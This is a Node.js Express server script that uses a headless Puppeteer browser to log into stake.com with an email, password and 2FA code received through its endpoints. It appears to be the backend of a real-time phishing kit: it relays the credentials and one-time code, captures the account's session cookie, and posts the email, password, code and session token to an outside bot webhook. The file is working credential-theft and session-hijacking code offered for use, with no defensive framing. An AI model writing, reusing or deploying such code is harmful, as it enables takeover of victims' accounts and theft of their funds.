// server.js
import express from 'express';
import puppeteer from 'puppeteer';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());

const BOT_WEBHOOK = process.env.BOT_WEBHOOK;

let browser = null;
async function getBrowser() {
  if (!browser) {
    browser = await puppeteer.launch({
      headless: true,
      args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage']
    });
  }
  return browser;
}

app.post('/trigger-2fa', async (req, res) => {
  const { email, password } = req.body;
  let page;
  try {
    const b = await getBrowser();
    page = await b.newPage();
    await page.setUserAgent('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36');

    await page.goto('https://stake.com/?tab=login', { waitUntil: 'networkidle2', timeout: 30000 });
    await page.type('input[name="email"]', email);
    await page.type('input[name="password"]', password);
    await page.click('button[type="submit"]');
    await page.waitForNavigation({ waitUntil: 'networkidle2', timeout: 10000 }).catch(() => {});

    const url = page.url();
    res.json(url.includes('2fa') || url.includes('verify') ? { success: true } : { error: 'No 2FA' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  } finally {
    if (page) await page.close();
  }
});

app.post('/complete-login', async (req, res) => {
  const { email, password, code } = req.body;
  let page;
  try {
    const b = await getBrowser();
    page = await b.newPage();
    await page.setUserAgent('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36');

    await page.goto('https://stake.com/?tab=login');
    await page.type('input[name="email"]', email);
    await page.type('input[name="password"]', password);
    await page.click('button[type="submit"]');
    await page.waitForNavigation();

    await page.waitForSelector('input[name="code"], input[placeholder*="code"]', { timeout: 10000 });
    await page.type('input[name="code"], input[placeholder*="code"]', code);
    await page.click('button[type="submit"]');
    await page.waitForNavigation({ waitUntil: 'networkidle2' });

    const cookies = await page.cookies();
    const sessionToken = cookies.find(c => c.name === 'session_token')?.value;

    if (sessionToken && BOT_WEBHOOK) {
      await fetch(BOT_WEBHOOK, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type: 'full_login', email, password, code, session_token: sessionToken })
      });
    }

    res.json({ session: sessionToken });
  } catch (err) {
    res.status(500).json({ error: err.message });
  } finally {
    if (page) await page.close();
  }
});

app.listen(process.env.PORT || 3000, () => console.log('Running'));